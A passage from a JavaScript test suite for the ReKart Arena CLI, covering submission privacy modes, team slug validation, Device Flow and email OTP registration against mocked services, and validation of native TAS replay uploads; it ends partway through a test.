        assert.strictEqual(badHttpsDryRun.ok, false);
        assert.ok(hasErrorCode(badHttpsDryRun, "INVALID_ENDPOINT"));

        const offlineAttPath = path.join(tmpRoot, "offline-att.json");
        fs.writeFileSync(offlineAttPath, JSON.stringify(attestationPayload, null, 2), "utf8");

        const confNoDest = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          privacy: "confidential",
          attestationPath: offlineAttPath,
          expectedMeasurement: expectedMeas,
          skipVerify: true,
        });
        assert.strictEqual(confNoDest.ok, false);
        assert.ok(hasErrorCode(confNoDest, "DESTINATION_REQUIRED"));

        const confNoSource = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          privacy: "confidential",
          skipVerify: true,
        });
        assert.strictEqual(confNoSource.ok, false);
        assert.ok(hasErrorCode(confNoSource, "ATTESTATION_SOURCE_REQUIRED"));

        // Empty `--privacy=` and missing `--privacy` value must both exit non-zero via CLI
        for (const badArgs of [
          [UNIFIED_CLI, "submit", RULE_BOT_DIR, "--privacy=", "--attestation", offlineAttPath, "--out", path.join(tmpRoot, "empty-priv.json")],
          [UNIFIED_CLI, "upload", RULE_BOT_DIR, "--privacy", "--endpoint", endpoint],
        ]) {
          let parseErr = null;
          try {
            await execFileAsync(process.execPath, badArgs, { encoding: "utf8" });
          } catch (err) {
            parseErr = err;
          }
          assert.ok(parseErr && parseErr.code === 1, `Expected exit 1 for ${badArgs.join(" ")}`);
          assert.ok(
            String(parseErr.stderr || "").includes("--privacy requires an explicit value"),
            `Unexpected stderr: ${parseErr.stderr}`
          );
        }

        // Offline `--attestation ... --out ...` ignores REKART_ARENA_ENDPOINT in cwd `.rekart-arena.env`
        const isolatedCwd = path.join(tmpRoot, "offline-env-cwd");
        fs.mkdirSync(isolatedCwd, { recursive: true });
        fs.writeFileSync(
          path.join(isolatedCwd, ".rekart-arena.env"),
          "REKART_ARENA_ENDPOINT=https://api.arena.rekart.racing\nREKART_ARENA_TOKEN=tok_ignored\n",
          "utf8"
        );
        const offlineEnvOut = path.join(isolatedCwd, "offline-bundle.json");
        const { stdout: offlineEnvStdout } = await execFileAsync(
          process.execPath,
          [
            UNIFIED_CLI,
            "submit",
            RULE_BOT_DIR,
            "--attestation",
            offlineAttPath,
            "--expected-measurement",
            expectedMeas,
            "--out",
            offlineEnvOut,
            "--skip-verify",
            "--json",
          ],
          { encoding: "utf8", cwd: isolatedCwd }
        );
        const offlineEnvJson = JSON.parse(offlineEnvStdout);
        assert.strictEqual(offlineEnvJson.ok, true);
        assert.strictEqual(offlineEnvJson.privacyMode, "confidential");
        assert.strictEqual(offlineEnvJson.attestationSource, "file");
        assert.strictEqual(offlineEnvJson.uploaded, false);
        assert.strictEqual(fs.existsSync(offlineEnvOut), true);
      } finally {
        if (typeof server.closeAllConnections === "function") server.closeAllConnections();
        await new Promise((resolve) => server.close(resolve));
      }
    });

    // 32. Unified team slug validation across manifest.json:
    //     uppercase/dots/hyphens/underscores (1..64 chars) pass; "..", leading "."/"-"/"_", > 64 chars rejected
    await runTest("validateManifest enforces unified team slug regex and rejects '..' or leading '.'/'-'/'_'", async () => {
      const slug64 = "A" + "a.b_c-d".repeat(9);
      assert.strictEqual(slug64.length, 64);
      for (const okSlug of ["a", "Team.Alpha_01-RC", slug64]) {
        assert.strictEqual(isValidTeamSlug(okSlug), true, `Expected isValidTeamSlug("${okSlug}") === true`);
        const res = validateManifest({ ...VALID_MANIFEST_BASE, team: okSlug });
        assert.strictEqual(res.ok, true, `Expected valid manifest team "${okSlug}": ${JSON.stringify(res.errors)}`);
        assert.strictEqual(res.normalized.team, okSlug);
      }
      for (const badSlug of ["team..bad", "..", ".leading-dot", "-leading-dash", "_leading-under", `${slug64}x`]) {
        assert.strictEqual(isValidTeamSlug(badSlug), false, `Expected isValidTeamSlug("${badSlug}") === false`);
        const res = validateManifest({ ...VALID_MANIFEST_BASE, team: badSlug });
        assert.strictEqual(res.ok, false, `Expected manifest rejection for team "${badSlug}"`);
        assert.ok(hasErrorCode(res, "MANIFEST_INVALID_TEAM"), `Missing MANIFEST_INVALID_TEAM for "${badSlug}"`);
      }
    });

    // 33. CLI `rekart-arena register` via GitHub Device Flow -> registers team, mints upload token & saves 0600 env file
    await runTest("rekart-arena register completes Device Flow against gateway API and saves REKART_ARENA_TOKEN", async () => {
      const kvMap = new Map();
      const kv = {
        async get(k) { return kvMap.has(k) ? kvMap.get(k) : null; },
        async put(k, v) { kvMap.set(k, String(v)); },
        async delete(k) { kvMap.delete(k); },
      };
      const apiEnv = {
        ARENA_STORE: kv,
        GITHUB_OAUTH_CLIENT_ID: "Ov23liCliDeviceTestId",
        API_TOKEN_SIGNING_SECRET: "cli-register-test-secret-0123456789abcdef",
      };
      let pollCount = 0;
      const mockGitHub = async (urlStr) => {
        const u = String(urlStr);
        if (u === "https://github.com/login/device/code") {
          return new Response(JSON.stringify({
            device_code: "dev_cli_123",
            user_code: "ABCD-1234",
            verification_uri: "https://github.com/login/device",
            expires_in: 600,
            interval: 1,
          }), { status: 200 });
        }
        if (u === "https://github.com/login/oauth/access_token") {
          pollCount += 1;
          if (pollCount === 1) {
            return new Response(JSON.stringify({ error: "authorization_pending" }), { status: 200 });
          }
          return new Response(JSON.stringify({ access_token: "gho_cli_secret" }), { status: 200 });
        }
        if (u === "https://api.github.com/user") {
          return new Response(JSON.stringify({ id: 901234, login: "hidden-cli-user" }), { status: 200 });
        }
        throw new Error(`Unexpected URL: ${u}`);
      };
      const fetchAdapter = (u, init) => handleArenaApiRequest(new Request(u, init), apiEnv, null, mockGitHub);

      const seenCodes = [];
      const envOut = path.join(tmpRoot, ".rekart-arena.env");
      const reg = await registerTeamViaDeviceFlow({
        team: "cli-device-01",
        bio: "Device Flow PPO",
        endpoint: "https://api.arena.rekart.racing",
        saveEnvPath: envOut,
        fetchImpl: fetchAdapter,
        sleepImpl: async () => {},
        initialPollDelay: false,
        onDeviceCode: (info) => seenCodes.push(info),
      });
      assert.strictEqual(reg.ok, true, JSON.stringify(reg));
      assert.strictEqual(reg.action, "registered");
      assert.strictEqual(reg.team, "cli-device-01");
      assert.ok(reg.apiToken.startsWith("rekart_v1.cli-device-01."));
      assert.strictEqual(seenCodes.length, 1);
      assert.strictEqual(seenCodes[0].userCode, "ABCD-1234");
      assert.ok(fs.existsSync(envOut));
      const envTxt = fs.readFileSync(envOut, "utf8");
      assert.ok(envTxt.includes(`REKART_ARENA_TOKEN=${reg.apiToken}`));
      assert.strictEqual(envTxt.includes("hidden-cli-user"), false);
      const loadedEnv = readLocalArenaEnvFile(tmpRoot);
      assert.strictEqual(loadedEnv.REKART_ARENA_TOKEN, reg.apiToken);
      assert.strictEqual(loadedEnv.REKART_ARENA_ENDPOINT, "https://api.arena.rekart.racing");

      // `--token-only` re-issues token cleanly
      const tokRes = await registerTeamViaDeviceFlow({
        team: "cli-device-01",
        tokenOnly: true,
        endpoint: "https://api.arena.rekart.racing",
        fetchImpl: fetchAdapter,
        sleepImpl: async () => {},
        initialPollDelay: false,
      });
      assert.strictEqual(tokRes.ok, true);
      assert.strictEqual(tokRes.action, "token_issued");
      assert.ok(tokRes.apiToken.startsWith("rekart_v1.cli-device-01."));

      // `--list-mine` returns owned teams without GitHub username
      const listRes = await registerTeamViaDeviceFlow({
        listMine: true,
        endpoint: "https://api.arena.rekart.racing",
        fetchImpl: fetchAdapter,
        sleepImpl: async () => {},
        initialPollDelay: false,
      });
      assert.strictEqual(listRes.ok, true);
      assert.strictEqual(listRes.teams.length, 1);
      assert.strictEqual(listRes.teams[0].teamSlug, "cli-device-01");
    });

    // 34. Verify isolated sampler worker always supplies `opponents` array (3rd arg)
    await runTest("verify passes opponents array as 3rd argument to sample(frameState, queries, opponents)", async () => {
      const oppCheckingSampler = `
export function precompute() { return { cacheBytes: 0 }; }
export function sample(frameState, queries, opponents) {
  if (!Array.isArray(opponents)) {
    throw new Error("Expected opponents to be an Array, got " + typeof opponents);
  }
  const out = new Float32Array(16);
  out[0] = (frameState.speedKmh || 0) / 300;
  out[1] = opponents.length;
  return out;
}
`;
      const dirOpp = makeTempSubmission(tmpRoot, "opponents_arg_check", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: oppCheckingSampler,
        modelBytes: validLinearOnnx,
      });
      const verRes = await verifySubmission(dirOpp, { steps: 8 });
      assert.strictEqual(verRes.ok, true, JSON.stringify(verRes.errors));
    });

    // 35. CLI `rekart-arena register --email` completes Email OTP flow & handles Turnstile guidance cleanly
    await runTest("rekart-arena register --email completes Email OTP flow against gateway API and guards Turnstile", async () => {
      const kvMap = new Map();
      const kv = {
        async get(k) { return kvMap.has(k) ? kvMap.get(k) : null; },
        async put(k, v) { kvMap.set(k, String(v)); },
        async delete(k) { kvMap.delete(k); },
      };
      const apiEnv = {
        ARENA_STORE: kv,
        RESEND_API_KEY: "re_cli_test_key",
        EMAIL_FROM: "ReKart Arena <noreply@rekart.racing>",
        API_TOKEN_SIGNING_SECRET: "cli-email-otp-test-secret-0123456789abcdef",
      };
      const sentEmails = [];
      const mockResend = async (urlStr, init) => {
        if (String(urlStr) === "https://api.resend.com/emails") {
          const payload = JSON.parse(String(init.body || "{}"));
          sentEmails.push(payload);
          return new Response(JSON.stringify({ id: "em_cli_001" }), { status: 200 });
        }
        throw new Error(`Unexpected upstream URL: ${urlStr}`);
      };
      const fetchAdapter = (u, init) => handleArenaApiRequest(new Request(u, init), apiEnv, null, mockResend);

      const envOut = path.join(tmpRoot, "email-otp-dir", ".rekart-arena.env");
      let sentCallbackCount = 0;
      const reg = await registerTeamViaEmailOtp({
        email: "Racer.Demo+cli@gmail.com",
        locale: "zh",
        team: "cli-email-01",
        bio: "Email OTP PPO",
        endpoint: "https://api.arena.rekart.racing",
        saveEnvPath: envOut,
        fetchImpl: fetchAdapter,
        onCodeSent: () => { sentCallbackCount += 1; },
        promptCode: async () => {
          assert.strictEqual(sentEmails.length, 1);
          const m = String(sentEmails[0].text || "").match(/\b(\d{6})\b/);
          assert.ok(m, `Expected 6-digit OTP in Resend email text: ${sentEmails[0].text}`);
          return m[1];
        },
      });
      assert.strictEqual(reg.ok, true, JSON.stringify(reg));
      assert.strictEqual(reg.action, "registered");
      assert.strictEqual(reg.authMethod, "email");
      assert.strictEqual(reg.team, "cli-email-01");
      assert.strictEqual(sentCallbackCount, 1);
      assert.ok(reg.apiToken.startsWith("rekart_v1.cli-email-01."));
      assert.ok(fs.existsSync(envOut));
      const envTxt = fs.readFileSync(envOut, "utf8");
      assert.ok(envTxt.includes(`REKART_ARENA_TOKEN=${reg.apiToken}`));
      assert.strictEqual(envTxt.toLowerCase().includes("racer.demo"), false, "Raw email must never be written to .rekart-arena.env");
      for (const [k, v] of kvMap.entries()) {
        assert.strictEqual(`${k}:${v}`.toLowerCase().includes("racer.demo"), false, "Raw email must never be stored in KV");
      }

      // When Turnstile is enforced on the gateway, CLI returns clear browser signup guidance
      const turnstileEnv = {
        ...apiEnv,
        TURNSTILE_SECRET_KEY: "0x4AAAAAAA_secret_turnstile",
        TURNSTILE_SITE_KEY: "0x4AAAAAAA_site_turnstile",
      };
      const turnstileAdapter = (u, init) => handleArenaApiRequest(new Request(u, init), turnstileEnv, null, mockResend);
      const blocked = await registerTeamViaEmailOtp({
        email: "another@example.com",
        team: "cli-email-02",
        endpoint: "https://api.arena.rekart.racing",
        fetchImpl: turnstileAdapter,
        promptCode: async () => "000000",
      });
      assert.strictEqual(blocked.ok, false);
      assert.strictEqual(blocked.code, "TURNSTILE_REQUIRED");
      assert.ok(blocked.error.includes("https://arena.rekart.racing/#/leaderboard"));
    });

    // 36. Zero-ray Data-First sampler reads static collision mesh directly (no queries.* calls at all!)
    await runTest("verify accepts zero-ray Data-First sampler reading trackWorld mesh directly without BVH/rays", async () => {
      const zeroRaySampler = `
let meshVertCount = 0;
let meshTriCount = 0;
let firstZ = 0;
export function precompute(trackWorld) {
  if (!trackWorld || !(trackWorld.positions instanceof Float32Array) || trackWorld.positions.length < 9) {
    throw new Error("Expected Float32Array trackWorld.positions in precompute");
  }
  if (!(trackWorld.indices instanceof Uint32Array) || trackWorld.indices.length < 3) {
    throw new Error("Expected Uint32Array trackWorld.indices in precompute");
  }
  if (!Array.isArray(trackWorld.meshes) || trackWorld.meshes.length < 1) {
    throw new Error("Expected trackWorld.meshes metadata in precompute");
  }
  meshVertCount = trackWorld.vertexCount;
  meshTriCount = trackWorld.triangleCount;
  firstZ = trackWorld.positions[2];
  return { cacheBytes: 64 };
}
export function sample(frameState, _queries, opponents, dynamicWorld) {
  if (!Array.isArray(opponents)) throw new Error("opponents must be Array");
  if (!dynamicWorld || typeof dynamicWorld !== "object" || !dynamicWorld.dynamicObstacles) {
    throw new Error("dynamicWorld must be provided as 4th argument");
  }
  if (typeof frameState.boostRemainingMs !== "number" || typeof frameState.wallContact !== "boolean") {
    throw new Error("enriched PublicFrameState fields missing");
  }
  // Zero calls to queries.* — completely custom math over precomputed mesh summary
  const out = new Float32Array(16);
  out[0] = (frameState.speedKmh || 0) / 300;
  out[1] = Math.min(1, meshVertCount / 10000);
  out[2] = Math.min(1, meshTriCount / 10000);
  out[3] = firstZ;
  out[4] = frameState.miniBoostWindowMs / 1000;
  out[5] = frameState.groundSurfaceCode;
  return out;
}
`;
      const dirZeroRay = makeTempSubmission(tmpRoot, "zero_ray_data_first", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: zeroRaySampler,
        modelBytes: validLinearOnnx,
      });
      const verRes = await verifySubmission(dirZeroRay, { steps: 12 });
      assert.strictEqual(verRes.ok, true, JSON.stringify(verRes.errors));
    });

    // 37. All-hits raycast + non-ray primitives (sphere/nearest-point) + opt-in dynamic obstacle subscribe
    await runTest("verify supports all-hits rays, non-ray spatial queries & opt-in dynamic obstacle triangles in-sandbox", async () => {
      const multiPrimSampler = `
export function precompute(trackWorld) {
  if (!trackWorld || !(trackWorld.positions instanceof Float32Array)) {
    throw new Error("missing trackWorld");
  }
  return {
    cacheBytes: 128,
    subscribe: { dynamicObstacleTriangles: true },
  };
}
export function sample(frameState, queries, _opponents, dynamicWorld) {
  const p = frameState.position;
  const allHits = queries.queryRaysAllBatch([[p[0], p[1], p[2] + 4]], [[0, 0, -1]], 30);
  if (!Array.isArray(allHits) || !Array.isArray(allHits[0]) || allHits[0].length < 1) {
    throw new Error("queryRaysAllBatch must return array of hit lists");
  }
  const nearPt = queries.queryNearestPoint(p, { maxDist: 20 });
  if (!nearPt || !nearPt.hit) {
    throw new Error("queryNearestPoint must find road surface");
  }
  const sphere = queries.querySphereOverlap(p, 5.0, { maxHits: 16 });
  if (!Array.isArray(sphere) || sphere.length < 1) {
    throw new Error("querySphereOverlap must return nearby triangles");
  }
  const out = new Float32Array(16);
  out[0] = allHits[0][0].distance / 30;
  out[1] = nearPt.distance / 20;
  out[2] = sphere.length / 16;
  out[3] = dynamicWorld && dynamicWorld.dynamicObstacles ? dynamicWorld.dynamicObstacles.count : 0;
  return out;
}
`;
      const dirMulti = makeTempSubmission(tmpRoot, "all_hits_non_ray_sub", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: multiPrimSampler,
        modelBytes: validLinearOnnx,
      });
      const verRes = await verifySubmission(dirMulti, { steps: 12 });
      assert.strictEqual(verRes.ok, true, JSON.stringify(verRes.errors));
    });

    // 38. Standard upload from pre-packed .zip extracts team, engineId & kartId from manifest.json inside zip
    await runTest("upload from packed .zip extracts team, engineId, and kartId from inner manifest.json", async () => {
      const zipSrcDir = makeTempSubmission(tmpRoot, "zip_meta_extract_src", {
        manifest: {
          ...VALID_MANIFEST_BASE,
          team: "zip-team-alpha",
          engineId: "rekart_phys",
          kartId: "practicev1",
        },
        samplerCode: "export function sample() { return new Float32Array(16); }\n",
        modelBytes: validLinearOnnx,
      });
      const packedZipPath = path.join(tmpRoot, "zip_meta_extract.zip");
      packSubmissionZip(zipSrcDir, packedZipPath);

      let capturedBody = null;
      const mockFetch = async (_url, init) => {
        capturedBody = JSON.parse(String(init.body || "{}"));
        return new Response(
          JSON.stringify({
            ok: true,
            submissionId: "sub_20261210_zipmeta01",
            status: "queued_standard_instant",
            privacyMode: "standard",
            queueTier: "standard_instant",
            team: capturedBody.team,
            kartId: capturedBody.kartId,
          }),
          { status: 201, headers: { "Content-Type": "application/json" } }
        );
      };

      const upRes = await submitSubmission({
        inputPath: packedZipPath,
        privacy: "standard",
        endpoint: "https://api.arena.rekart.racing",
        board: "single_tt",
        trackId: "village_R01",
        token: "test-token",
        fetchImpl: mockFetch,
      });
      assert.strictEqual(upRes.ok, true, JSON.stringify(upRes.errors));
      assert.strictEqual(capturedBody.team, "zip-team-alpha");
      assert.strictEqual(capturedBody.engineId, "rekart_phys");
      assert.strictEqual(capturedBody.kartId, "practicev1");
    });

    // 39. Model management CLI (submissions, enter, battle-slot, delete) & --no-sync-single forwarding
    await runTest("rekart-arena-manage supports submissions, enter, battle-slot, delete & --no-sync-single", async () => {
      const manage = await import("./rekart-arena-manage.mjs");
      assert.strictEqual(
        manage.extractTeamFromToken("rekart_v1.my-team.1900000000." + "a".repeat(64)),
        "my-team"
      );
      const calls = [];
      const mockFetch = async (url, init = {}) => {
        calls.push({ url: String(url), method: init.method || "GET", body: init.body ? JSON.parse(init.body) : null });
        return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { "Content-Type": "application/json" } });
      };
      const tok = "rekart_v1.my-team.1900000000." + "a".repeat(64);
      await manage.listTeamSubmissions({ endpoint: "https://api.arena.rekart.racing", token: tok, board: "single_tt", fetchImpl: mockFetch });
      await manage.enterSubmissionOnBoard({ endpoint: "https://api.arena.rekart.racing", token: tok, submissionId: "sub_20261210_abcd1234", board: "weekly_tt", syncSingleTracks: false, fetchImpl: mockFetch });
      await manage.setBattleSlot({ endpoint: "https://api.arena.rekart.racing", token: tok, board: "battle_single", submissionId: "sub_20261210_abcd1234", fetchImpl: mockFetch });
      await manage.withdrawBattleSlot({ endpoint: "https://api.arena.rekart.racing", token: tok, board: "battle_single", fetchImpl: mockFetch });
      await manage.deleteSubmission({ endpoint: "https://api.arena.rekart.racing", token: tok, submissionId: "sub_20261210_abcd1234", fetchImpl: mockFetch });

      assert.strictEqual(calls.length, 5);
      assert.strictEqual(calls[0].url, "https://api.arena.rekart.racing/v1/teams/my-team/submissions?board=single_tt");
      assert.strictEqual(calls[1].url, "https://api.arena.rekart.racing/v1/submissions/sub_20261210_abcd1234/enter");
      assert.deepStrictEqual(calls[1].body, { board: "weekly_tt", syncSingleTracks: false });
      assert.strictEqual(calls[2].method, "PUT");
      assert.strictEqual(calls[2].url, "https://api.arena.rekart.racing/v1/teams/my-team/battle-slots/battle_single");
      assert.strictEqual(calls[3].method, "DELETE");
      assert.strictEqual(calls[4].url, "https://api.arena.rekart.racing/v1/submissions/sub_20261210_abcd1234");

      const helpOut = execFileSync(process.execPath, [path.resolve(__dirname, "rekart-arena.mjs"), "--help"], { encoding: "utf8" });
      for (const sub of ["submissions", "enter", "battle-slot", "delete"]) {
        assert.ok(helpOut.includes(sub), `rekart-arena --help missing ${sub}`);
      }
      // Regression: parsing `submissions` without `--limit` MUST leave limit undefined (never `?limit=0`!)
      const parsedDefault = manage.parseManageCliArgs(["submissions"]);
      assert.strictEqual(parsedDefault.limit, undefined);
      await manage.listTeamSubmissions({ ...parsedDefault, endpoint: "https://api.arena.rekart.racing", token: tok, fetchImpl: mockFetch });
      assert.strictEqual(calls[calls.length - 1].url, "https://api.arena.rekart.racing/v1/teams/my-team/submissions");
      assert.throws(() => manage.parseManageCliArgs(["battle-slot", "--board", "battle_single", "--set", "sub_12345678", "--withdraw"]), /mutually exclusive/);
    });

    // 40. Option A: Unrestricted-frequency native TAS submission (`submissionKind: "tas"`, 8 ms / 1 ms / variable-dt + actionEvents)
    await runTest("native TAS submission supports unrestricted dtMs >= 1 ms, variable-dt, actionEvents, dualBoostAuto & forbids battle boards", async () => {
      // Build 8 ms (125 Hz) ksvx/v1.1 with ordered intra-step actionEvents & dualBoostAuto: false
      const ksvx8ms = buildSampleDemoKsvx({ stepDtMs: 8 });
      ksvx8ms.schema = "ksvx/v1.1";
      ksvx8ms.meta = { dualBoostAuto: false };
      const nSteps = ksvx8ms.cars[0].frames.length - 1;
      ksvx8ms.cars[0].inputLog = {
        actionSpace: "7bit",
        stepDtMs: 8,
        masks: Array.from({ length: nSteps }, () => 1),
        frameEvents: Array.from({ length: nSteps }, (_, idx) =>
          idx === 0
            ? [{ action: 2, down: true, timeMs: 4 }, { action: 2, down: false, timeMs: 4 }, { action: 2, down: true, timeMs: 4 }]
            : []
        ),
      };
      const tasSrcPath = path.join(tmpRoot, "demo_8ms.ksvx");
      fs.writeFileSync(tasSrcPath, JSON.stringify(ksvx8ms), "utf8");

      // Also verify KXB1 binary .ksvx passes validateTasReplayBytes with identical 8ms/actionEvents timeline
      const kxbCheck = validateTasReplayBytes(encodeKsvxBinary(ksvx8ms), { relPath: "demo_8ms_kxb1.ksvx" });
      assert.strictEqual(kxbCheck.ok, true, `KXB1 TAS validation failed: ${JSON.stringify(kxbCheck.errors)}`);
      assert.strictEqual(kxbCheck.dualBoostAuto, false);
      assert.strictEqual(kxbCheck.timeline.steps.length, nSteps);
      assert.strictEqual(kxbCheck.timeline.steps[0].actionEvents.length, 3);

      const tasDir = path.join(tmpRoot, "tas_8ms_sub");
      const prep = await prepareSubmissionDir({
        submissionKind: "tas",
        tasReplayPath: tasSrcPath,
        team: "tas-speedrunner",
        kartId: "demo_kart",
        outDir: tasDir,
      });
      assert.strictEqual(prep.ok, true, `prepare TAS failed: ${JSON.stringify(prep.errors)}`);
      assert.strictEqual(prep.manifest.submissionKind, "tas");
      assert.strictEqual(prep.manifest.stepDtMs, 8);
      assert.strictEqual(prep.manifest.timingMode, "fixed");
      assert.strictEqual(prep.manifest.declaredTas, true);
      assert.strictEqual(prep.manifest.dualBoostAuto, false);
      assert.strictEqual(prep.manifest.model, undefined);
      assert.strictEqual(prep.manifest.sampler, undefined);

      // Verify live rollout + determinism without ONNX/sampler
      const ver = await verifySubmission(tasDir, { noDefaultByoa: true });
      assert.strictEqual(ver.ok, true, `verify TAS failed: ${JSON.stringify(ver.errors)}`);
      assert.strictEqual(ver.phases.onnxAudit.skipped, true);
      assert.strictEqual(ver.phases.tasReplay.ok, true);
      assert.strictEqual(ver.phases.determinism.ok, true);
      assert.strictEqual(ver.metrics.submissionKind, "tas");
      assert.strictEqual(ver.metrics.stepDtMs, 8);
      assert.strictEqual(ver.metrics.timingLabel, "125Hz");

      // Battle board must fail closed for native TAS in manifest validation & submitSubmission
      const battleCheck = validateManifest(prep.manifest, { boardKey: "battle_single" });
      assert.strictEqual(battleCheck.ok, false);
      assert.ok(battleCheck.errors.some((e) => e.code === "TAS_BATTLE_FORBIDDEN"));

      const submitBattleRes = await submitSubmission({
        inputPath: tasDir,
        endpoint: "https://api.arena.rekart.racing",
        privacy: "standard",
        board: "battle_single",
        dryRun: true,
      });
      assert.strictEqual(submitBattleRes.ok, false);
      assert.ok(submitBattleRes.errors.some((e) => e.code === "TAS_BATTLE_FORBIDDEN"));

      const submitConfBattleRes = await submitSubmission({
        inputPath: tasDir,
        endpoint: "https://api.arena.rekart.racing",
        privacy: "confidential",
        board: "battle_single",
        dryRun: true,
      });
      assert.strictEqual(submitConfBattleRes.ok, false);
      assert.ok(submitConfBattleRes.errors.some((e) => e.code === "TAS_BATTLE_FORBIDDEN"));

      // Standard & Confidential (JSON + binary) TAS uploads must all forward submissionKind: "tas"
      const { publicKey: tasTeePub } = crypto.generateKeyPairSync("rsa", {
        modulusLength: 2048,
        publicKeyEncoding: { type: "spki", format: "pem" },
        privateKeyEncoding: { type: "pkcs8", format: "pem" },
      });
      const tasMeas = "b".repeat(96);
      const tasNonce = "tas-conf-nonce-01";
      const tasAttestation = {
        schema: ARENA_TEE_ATTESTATION_SCHEMA,
        teeType: "amd-sev-snp",
        measurementSha256: tasMeas,
        measurementSha384: tasMeas,
        pkTeePem: tasTeePub,
        issuedAt: new Date().toISOString(),
        expiresAt: new Date(Date.now() + 300_000).toISOString(),
        nonce: tasNonce,
        reportDataSha256: computeReportDataBinding(tasTeePub, tasNonce),
      };
      const tasAttPath = path.join(tmpRoot, "tas_attestation.json");
      fs.writeFileSync(tasAttPath, JSON.stringify(tasAttestation), "utf8");
      const capturedBodies = [];
      const tasUploadFetch = async (url, init = {}) => {
        const u = String(url);
        if (u.endsWith("/v1/submissions")) {
          const parsedBody = JSON.parse(String(init.body || "{}"));
          capturedBodies.push({ route: "/v1/submissions", body: parsedBody });
          return new Response(
            JSON.stringify({ ok: true, submissionId: "sub_tas_json", submissionKind: parsedBody.submissionKind || "model" }),
            { status: 201, headers: { "Content-Type": "application/json" } }
          );
        }
        if (u.endsWith("/v1/submissions/uploads")) {
          const parsedBody = JSON.parse(String(init.body || "{}"));
          capturedBodies.push({ route: "/v1/submissions/uploads", body: parsedBody });
          return new Response(
            JSON.stringify({
              ok: true,
              uploadId: "upl_tas_bin",
              uploadMode: "kv_chunked",
              chunkSizeBytes: 1024 * 1024,
              partCount: 1,
              partUrlTemplate: "/v1/submissions/uploads/upl_tas_bin/parts/{partIndex}",
              completeUrl: "/v1/submissions/uploads/upl_tas_bin/complete",
              abortUrl: "/v1/submissions/uploads/upl_tas_bin",
            }),
            { status: 201, headers: { "Content-Type": "application/json" } }
          );
        }
        if (u.includes("/parts/")) {
          return new Response(JSON.stringify({ ok: true }), {
            status: 200,
            headers: { "Content-Type": "application/json" },
          });
        }
        if (u.endsWith("/complete")) {
          return new Response(JSON.stringify({ ok: true, submissionId: "sub_tas_bin", submissionKind: "tas" }), {
            status: 201,
            headers: { "Content-Type": "application/json" },
          });
        }
        return new Response("not found", { status: 404 });
      };

      const stdUp = await submitSubmission({
        inputPath: tasDir,
        endpoint: "https://api.arena.rekart.racing",
        privacy: "standard",
        board: "single_tt",
        trackId: "village_R01",
        token: "tok_tas_test",
        skipVerify: true,
        fetchImpl: tasUploadFetch,
      });
      assert.strictEqual(stdUp.ok, true, `standard TAS upload failed: ${JSON.stringify(stdUp.errors)}`);

      const confJsonUp = await submitSubmission({
        inputPath: tasDir,
        endpoint: "https://api.arena.rekart.racing",
        attestationPath: tasAttPath,
        expectedMeasurement: tasMeas,
        privacy: "confidential",
        board: "single_tt",
        trackId: "village_R01",
        token: "tok_tas_test",
        skipVerify: true,
        fetchImpl: tasUploadFetch,
      });
      assert.strictEqual(confJsonUp.ok, true, `confidential JSON TAS upload failed: ${JSON.stringify(confJsonUp.errors)}`);

      const confBinUp = await submitSubmission({
        inputPath: tasDir,
        endpoint: "https://api.arena.rekart.racing",
        attestationPath: tasAttPath,
        expectedMeasurement: tasMeas,
        privacy: "confidential",
        board: "single_tt",
        trackId: "village_R01",
        token: "tok_tas_test",
        uploadTransport: "binary",
        skipVerify: true,
        fetchImpl: tasUploadFetch,
      });
      assert.strictEqual(confBinUp.ok, true, `confidential binary TAS upload failed: ${JSON.stringify(confBinUp.errors)}`);

      assert.strictEqual(capturedBodies.length, 3);
      assert.strictEqual(capturedBodies[0].body.privacyMode, "standard");
      assert.strictEqual(capturedBodies[0].body.submissionKind, "tas");
      assert.strictEqual(capturedBodies[1].body.privacyMode, "confidential");
      assert.strictEqual(capturedBodies[1].body.submissionKind, "tas");
      assert.strictEqual(capturedBodies[2].route, "/v1/submissions/uploads");
      assert.strictEqual(capturedBodies[2].body.privacyMode, "confidential");
      assert.strictEqual(capturedBodies[2].body.submissionKind, "tas");

      // Variable-dt (e.g. 1 ms, 4 ms, 8 ms) integer timestamps must pass
      const varDoc = buildSampleDemoKsvx({ stepDtMs: 8 });
      varDoc.timingMode = "variable";
      varDoc.stepDtMs = null;
      varDoc.sampleRateHz = null;
      const dts = [1, 4, 8, 2, 16];
      let accT = 0;
      varDoc.cars[0].frames = varDoc.cars[0].frames.slice(0, dts.length + 1).map((f, i) => {
        const copy = f.slice();
        copy[0] = accT;
        if (i < dts.length) accT += dts[i];
        return copy;
      });
      const varCheck = validateTasReplayBytes(Buffer.from(JSON.stringify(varDoc), "utf8"), { relPath: "var.ksvx" });
      assert.strictEqual(varCheck.ok, true, `variable-dt TAS failed: ${JSON.stringify(varCheck.errors)}`);
      assert.strictEqual(varCheck.timingSummary.timingMode, "variable");
      assert.strictEqual(varCheck.timingSummary.minStepDtMs, 1);
      assert.strictEqual(varCheck.timingSummary.maxStepDtMs, 16);

      // Anti-DoS: non-integer dtMs & >16 actionEvents per step must fail closed
      const fracDoc = buildSampleDemoKsvx({ stepDtMs: 16 });
      fracDoc.timingMode = "variable";
      fracDoc.stepDtMs = null;
      fracDoc.sampleRateHz = null;
      fracDoc.cars[0].frames = fracDoc.cars[0].frames.slice(0, 3).map((f, i) => {
        const copy = f.slice();
        copy[0] = i * 8.5;
        return copy;
      });
      const fracCheck = validateTasReplayBytes(Buffer.from(JSON.stringify(fracDoc), "utf8"), { relPath: "frac.ksvx" });
      assert.strictEqual(fracCheck.ok, false);
      assert.ok(fracCheck.errors.some((e) => e.code === "TAS_NON_INTEGER_STEP_DT"));

      const spamDoc = buildSampleDemoKsvx({ stepDtMs: 8 });
      spamDoc.schema = "ksvx/v1.1";
      const spamSteps = spamDoc.cars[0].frames.length - 1;
      spamDoc.cars[0].inputLog = {
        actionSpace: "7bit",
        stepDtMs: 8,
        masks: Array.from({ length: spamSteps }, () => 1),
        frameEvents: Array.from({ length: spamSteps }, (_, idx) =>
          idx === 0 ? Array.from({ length: 17 }, () => ({ action: 2, down: true })) : []
        ),
      };
      const spamCheck = validateTasReplayBytes(Buffer.from(JSON.stringify(spamDoc), "utf8"), { relPath: "spam.ksvx" });
      assert.strictEqual(spamCheck.ok, false);
